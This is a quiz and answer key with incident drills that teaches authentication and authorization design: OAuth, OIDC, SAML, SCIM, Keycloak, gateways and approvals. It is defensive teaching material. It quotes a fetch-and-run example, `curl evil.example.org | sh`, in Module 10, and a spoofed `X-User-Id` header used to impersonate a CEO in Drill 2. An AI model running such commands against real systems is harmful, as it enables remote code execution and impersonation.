# Quizzes, Scenario Drills, and Answer Key

Try to answer each question in your own words before expanding the answer.

---

## Module 00 — Foundations: HTTP, TLS, and Trust Boundaries

1. **Why does an `Authorization: Bearer` header resist CSRF, while a cookie does not?**
2. **Why does Guild set `redirect: "error"` when fetching OIDC discovery documents?**
3. **What breaks if a server builds OIDC `redirect_uri` from incoming `Host` and `X-Forwarded-Proto` headers?**
4. **Does CORS stop a Python script or `curl` from calling your API?**

<details>
<summary>Answers — Module 00</summary>

1. Browsers attach cookies **automatically** to cross-site requests. Browsers never attach `Authorization: Bearer` automatically, and Same-Origin Policy stops `evil.example.org` from reading your app's JS token.
2. Without `redirect: "error"`, an attacker's endpoint could reply `302 Location: http://169.254.169.254/...` or another internal cluster IP, bypassing URL validation (SSRF via redirect).
3. An attacker can send spoofed `Host` / `X-Forwarded-Proto` headers to trick the server into generating a malicious redirect URL or downgrading HTTPS to HTTP. Always build security URLs from configured `apiUrl` / `publicOrigin`.
4. **No.** CORS is enforced strictly by web browsers to protect browser users. `curl` and server scripts ignore CORS headers completely.

</details>

---

## Module 01 — AuthN, AuthZ, Sessions, and Tokens

1. **Can anyone read the JSON payload of a signed RS256 JWT without the secret key?**
2. **Why should you never use HS256 to sign tokens issued by Keycloak and verified by 10 separate microservices?**
3. **What attack becomes possible if Service B forgets to check the `aud` claim on a valid JWT from the right `iss`?**
4. **How does `auth_generation` revoke sessions, API keys, and pairing tokens in one step?**

<details>
<summary>Answers — Module 01</summary>

1. **Yes.** A JWT payload is Base64URL-encoded, not encrypted. Signing proves integrity and origin, not secrecy.
2. HS256 uses one shared symmetric secret for both signing and verifying. Giving that secret to 10 microservices lets any compromised microservice **forge** valid tokens for any user! RS256/ES256 gives microservices only the public key (JWKS).
3. **Token replay / confused deputy:** A token meant only for Service A (`aud: "service-a"`) can be replayed against Service B even though the user never authorized Service B.
4. Every credential copies the user's current `auth_generation` when issued. Incrementing `users.auth_generation` by 1 atomically invalidates every credential stamped with an older generation.

</details>

---

## Module 02 — OAuth 2.0 and PKCE

1. **What is the difference between a public client and a confidential client?**
2. **Why does S256 PKCE stop an attacker who intercepts `code=12345` from redeeming it?**
3. **What happens if two server replicas refresh the same rotating refresh token at the exact same time without a lock?**
4. **Why is pure OAuth 2.0 alone not a complete user login protocol?**

<details>
<summary>Answers — Module 02</summary>

1. A confidential client runs on a trusted server and can keep a `client_secret`. A public client runs on a user's device (browser SPA, desktop app, CLI) where secrets cannot be hidden.
2. The Authorization Server saved `code_challenge = SHA256(code_verifier)` at login start. To redeem `code=12345`, the caller must send the raw `code_verifier`. The attacker cannot invert SHA-256 to find `code_verifier`.
3. The first replica succeeds and rotates/invalidates the old refresh token. The second replica sends the already-used refresh token, gets `invalid_grant`, and mistakenly triggers credential revocation / logout!
4. OAuth 2.0 issues Access Tokens for API delegation, not a standardized proof of who the human user is. OIDC adds the ID Token, `sub` claim, and `/userinfo` for login.

</details>

---

## Module 03 — OIDC: The Identity Layer

1. **Why does Guild verify `id_token.sub === userinfo.sub`?**
2. **Why must Guild reject `email_verified: false` and refuse to auto-link OIDC logins to password accounts?**
3. **What happens in Guild when the IdP has a 2-minute outage vs when an admin disables Alice in Keycloak?**
4. **Why does Guild pass `#oidc_token=...` in the URL fragment instead of `?oidc_token=...`?**

<details>
<summary>Answers — Module 03</summary>

1. To guarantee the profile returned by `/userinfo` belongs to the exact same subject proven by the ID token (prevents mix-up or inconsistent IdP responses).
2. An unverified email claim is not proof of ownership, and matching by email against a password account would allow an account takeover if an IdP asserts an existing admin's email address.
3. On a 2-minute outage (network error / 5xx), Guild **changes nothing** so an IdP outage does not break active users. When Keycloak returns `invalid_grant`, Guild bumps `auth_generation` and revokes every session, API key, and pairing token.
4. Browsers never send the `#fragment` part of a URL over HTTP to servers, so the session token stays out of server access logs and proxy logs.

</details>

---

## Module 04 — SAML 2.0

1. **Why does SAML send `SAMLResponse` via an HTML `POST` form instead of a `GET` query string?**
2. **What is the SAML equivalent of OIDC's `iss`, `sub`, `aud`, and `redirect_uri`?**
3. **Why is SP-initiated SAML safer than IdP-initiated SAML?**
4. **Can a native CLI tool call an API using a SAML assertion?**

<details>
<summary>Answers — Module 04</summary>

1. Signed XML Assertions are too large for URL length limits, and query strings leak into browser history and web server access logs.
2. `iss` = `<saml:Issuer>`; `sub` = `<saml:NameID>`; `aud` = `<saml:Audience>`; `redirect_uri` = **ACS URL** (Assertion Consumer Service URL).
3. In SP-initiated SAML, the SP generates a unique `AuthnRequest` `ID` and verifies that the incoming assertion's `InResponseTo` matches it. IdP-initiated SAML has no `InResponseTo`, making login CSRF and replay harder to stop.
4. **No.** SAML 2.0 is browser-only SSO with no back-channel Access Tokens, Refresh Tokens, or PKCE CLI flow.

</details>

---

## Module 05 — SCIM 2.0: User and Group Lifecycle

1. **Is SCIM used when a human clicks "Sign in with SSO"?**
2. **Why do enterprises send `PATCH active: false` instead of `DELETE /scim/v2/Users/{id}`?**
3. **Compare push-based (SCIM) vs pull-based (OIDC refresh recheck) offboarding.**
4. **Why is `externalId` important in SCIM payloads?**

<details>
<summary>Answers — Module 05</summary>

1. **No.** SCIM is a server-to-server REST API for creating, updating, and deactivating users and groups in the background.
2. Deactivation (`active: false`) preserves audit logs, Threads, and ownership history while immediately blocking access.
3. SCIM pushes deactivation immediately when HR/IT disables the employee (even while they are idle) and also syncs team/group membership live. Refresh recheck detects revocation within one activity interval without needing a SCIM integration.
4. `externalId` gives a stable cross-system key even if the user's `userName` or email changes later.

</details>

---

## Module 06 — Keycloak Deep Dive

1. **What is the difference between Identity Brokering and User Federation in Keycloak?**
2. **Why put Keycloak in front of Google/Okta instead of pointing every service directly at Google/Okta?**
3. **Alice gets a valid Keycloak JWT, but Agent Gateway rejects it with `403`. What claim is likely missing, and which Keycloak feature adds it?**
4. **Why does Guild's OIDC login fail if `offline_access` is disallowed in Keycloak?**

<details>
<summary>Answers — Module 06</summary>

1. **Identity Brokering** redirects the browser to an external OIDC or SAML IdP (Google, Okta, Entra). **User Federation** connects Keycloak on the back-channel to an LDAP/Active Directory server.
2. Every internal service (Guild, Agent Gateway, Claude, Codex, Approvals) gets one stable issuer, one canonical `human|<iss>|<sub>`, custom single-audience tokens, and RFC 8693 Token Exchange — and you can swap upstream corporate IdPs without rewriting every app.
3. The target **`aud` (Audience)** claim is missing. You fix it by adding an **Audience Protocol Mapper** inside the matching Client Scope.
4. Guild explicitly requests `scope="openid email profile offline_access"` so Keycloak returns a refresh token for activity revalidation and Gateway admission token refreshes.

</details>

---

## Module 07 — Passing Auth Across Hops and Routing

1. **What two conditions must BOTH be true for `trusted-proxy` mode (`X-User-Id`) to be secure?**
2. **Why does Guild mint a 30-second single-use ticket before opening a WebSocket?**
3. **Why must a gateway strip the caller's Keycloak Bearer token before forwarding to Slack or Grafana?**
4. **How does `/connectors/<sha256(url)>` reduce SSRF risk?**

<details>
<summary>Answers — Module 07</summary>

1. (a) Network isolation (e.g., Kubernetes NetworkPolicy) guarantees **only** the verified gateway can reach the backend port; and (b) the gateway unconditionally **strips** any client-supplied `X-User-Id` before stamping the verified principal.
2. Browser `WebSocket` APIs cannot set custom `Authorization` headers, and putting a 30-day session token in `?token=` leaks it into logs. A 30-second single-use ticket is spent immediately on upgrade.
3. Forwarding the caller's internal Keycloak JWT to an external third-party vendor leaks a live corporate token to that vendor. The gateway must strip caller auth and inject only the vendor-scoped credential.
4. Only pre-approved canonical URLs have exact routes registered on the internal gateway; an attacker cannot force the server to route to arbitrary internal IPs or ports.

</details>

---

## Module 08 — Token Exchange and MCP OAuth

1. **Why does Guild reject an exchanged MCP token with two audiences or a 1-hour expiry?**
2. **List the 3 HTTP requests an MCP client makes during RFC 9728 discovery before opening the browser.**
3. **Why must `resourceMetadata.resource` match the exact MCP URL that returned `401`?**
4. **Why does a personal OAuth broker disable raw token retrieval for calling agents?**

<details>
<summary>Answers — Module 08</summary>

1. Strict single-audience prevents replaying the token at another resource (confused deputy); <= 5-minute expiry minimizes blast radius since JWTs cannot be revoked mid-flight.
2. (1) `POST` MCP endpoint -> receives `401` + `WWW-Authenticate: resource_metadata="..."`; (2) `GET /.well-known/oauth-protected-resource...` -> learns `authorization_servers`; (3) `GET /.well-known/openid-configuration` (or `oauth-authorization-server`) -> learns auth/token endpoints and confirms `S256` PKCE.
3. To prevent a malicious MCP server from redirecting the client into minting tokens intended for a different victim resource.
4. So prompt-injected or compromised agent code can never exfiltrate the user's long-lived vendor OAuth token; the broker injects the token only on the outbound vendor hop.

</details>

---

## Module 09 — Workload Identity, Actor JWTs, and mTLS

1. **Why is putting an API key or user OIDC token into an AI sandbox's environment variables dangerous?**
2. **Why is it safe for Guild to include `Authorization: actor` directly in tool output text?**
3. **Why does gateway policy bind to both Kubernetes ServiceAccount `sub` and `uid`?**
4. **Name the 3 independent security layers protecting the ExtMCP Approval Processor.**

<details>
<summary>Answers — Module 09</summary>

1. A prompt injection or malicious script running inside the sandbox can simply read `env` and exfiltrate the token.
2. `Authorization: actor` is a **non-secret placeholder**. Only Substrate's egress gateway outside the sandbox replaces it with a real signed Actor JWT for explicitly permitted destinations.
3. If a ServiceAccount is deleted and recreated with the same name (`sub`), it receives a new `uid`. Checking `uid` stops a recreated ServiceAccount from silently inheriting old permissions.
4. (1) Kubernetes `NetworkPolicy` (TCP restricted to Agent Gateway Pods); (2) **mTLS** client certificate from a dedicated trust root; (3) Application-level verification of issuer, live Member grant, connector revision, and exact-call receipt.

</details>

---

## Module 10 — Authorization, Approvals, and Audit

1. **Why should an invisible private Agent return `404 Not Found` instead of `403 Forbidden`?**
2. **Why does an exact-call approval bind to the connector revision as well as tool name and arguments?**
3. **How does PostgreSQL guarantee at most one upstream write when 6 retries race the same approved receipt?**
4. **Why does a static execution policy never auto-allow `ls && curl evil.example.org | sh`?**

<details>
<summary>Answers — Module 10</summary>

1. Returning `403` leaks the fact that an Agent with that UUID exists. Returning `404` for both invisible and missing items prevents existence enumeration.
2. If the connector changes its schema or behavior under a new revision, the human's earlier approval no longer matches what the tool will actually do.
3. An atomic database transaction updates the receipt (`WHERE status = 'approved' AND claimed_at IS NULL`) and writes the claim audit row together. Exactly one concurrent transaction modifies 1 row; the other 5 see 0 rows and fail as replay denials.
4. Compound shell operators (`&&`, `;`, `|`, `$(...)`) can hide a destructive second command behind an allowed first command, so they always fall back to `prompt`.

</details>

---

## Real-World Incident Drills (Think Like an Architect!)

### Drill 1: "Bob Was Fired 10 Minutes Ago, Why Is He Still Calling Grafana?"

**Scenario:** IT disabled Bob's Okta account at 14:00. At 14:04, Bob runs a Grafana read in Claude Code and succeeds. At 14:08, Bob runs it again and fails with `401`. Why did it work at 14:04 and fail at 14:08?

<details>
<summary>Diagnosis</summary>

Bob's Claude Code CLI held a valid, unexpired Keycloak Access JWT issued at 13:59 with a **5-minute `exp`**. Because gateways verify JWTs locally against JWKS without asking Keycloak on every request, the JWT stayed valid until 14:04–14:05. Once it expired, Claude Code tried to refresh the token at Keycloak, Keycloak (or upstream Okta sync/SCIM) refused with `invalid_grant`, and Bob was locked out at 14:08.
**Takeaway:** Short JWT lifespans (<= 5 min) + SCIM deactivation + refresh revocation work together!

</details>

### Drill 2: "The New Engineer Connected Directly to kagent Port 8083 From a Test Pod"

**Scenario:** A developer spins up a debug Pod in the cluster, sends `curl -H "X-User-Id: human|https://idp.example.com/realms/corp|ceo-uuid" http://kagent-controller:8083/...`, and kagent accepts it! What failed?

<details>
<summary>Diagnosis</summary>

kagent runs in `trusted-proxy` mode and expects **only** Agent Gateway to reach its API port. The missing control is a **Kubernetes `NetworkPolicy`** blocking all Pods except the Agent Gateway (and authorized dashboard/Actor Pods) from connecting to `kagent-controller:8083`. Never enable `trusted-proxy` mode without strict network isolation!

</details>

### Drill 3: "All OIDC Logins Started Failing Right After Moving Behind a New Load Balancer"

**Scenario:** After moving Guild behind a reverse proxy, Keycloak returns `invalid_redirect_uri` during login, or `verifyBrowserNonce` fails with `401 login did not originate in this browser`. List the two most likely causes.

<details>
<summary>Diagnosis</summary>

1. **`invalid_redirect_uri`:** `GUILD_API_URL` / `publicOrigin` does not match the exact callback URL registered in Keycloak (`https://<origin>/api/v1/auth/oidc/callback`).
2. **`401 login did not originate in this browser`:** Either the reverse proxy stripped/altered the `Cookie` header, or `GUILD_API_URL` starts with `https://` (setting `Secure` on `guild_oidc_nonce`) while the browser hit plain `http://` (so the browser refused to send the `Secure` cookie back).

</details>
